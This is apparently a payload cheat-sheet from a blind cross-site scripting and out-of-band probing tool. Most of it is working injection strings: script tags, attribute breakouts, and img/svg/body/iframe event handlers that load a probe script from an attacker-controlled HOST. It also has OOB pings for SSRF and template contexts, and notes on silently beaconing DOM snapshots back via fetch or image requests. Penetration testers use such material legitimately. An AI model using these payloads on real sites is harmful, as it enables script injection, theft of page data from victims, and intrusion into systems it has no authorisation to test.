# Payload cheat-sheet

Replace `HOST` with your public base URL (e.g. `https://abcd.ngrok-free.app` or
`http://192.168.1.50:8000`) and `NAME` with a probe label. The dashboard
generator builds all of these for you automatically.

Probe script URL: `HOST/c/NAME.js`

## Reflected / stored (HTML context)

```html
<script src="HOST/c/NAME.js"></script>
```

## Breaking out of an attribute

```html
"><script src="HOST/c/NAME.js"></script>
'><script src="HOST/c/NAME.js"></script>
```

## No `<script>` allowed — event handlers

```html
<img src=x onerror="s=document.createElement('script');s.src='HOST/c/NAME.js';document.body.appendChild(s)">
<svg onload="s=document.createElement('script');s.src='HOST/c/NAME.js';document.body.appendChild(s)">
<body onload="import('HOST/c/NAME.js')">
<iframe src="javascript:import('HOST/c/NAME.js')">
```

## `javascript:` URI (href/src sinks)

```
javascript:import('HOST/c/NAME.js')
```

## Blind OOB ping (no JS execution needed)

Use these to confirm an injection point is reached even when a script won't run
(SSRF, email, log viewers, server-side template contexts, etc.). Any hit is
recorded in the dashboard under the OOB tab:

```
HOST/NAME
<img src="HOST/NAME-img">
<link rel=dns-prefetch href="HOST/NAME-dns">
```

## Notes

- The probe reports via `fetch` first; if that's blocked (strict CSP, no fetch)
  it falls back to an `<img>` beacon carrying a trimmed report.
- A DOM snapshot is truncated to 50 KB to keep callbacks small.
- Everything on the victim side is wrapped in try/catch, so a blocked channel
  fails silently instead of erroring on the host page.
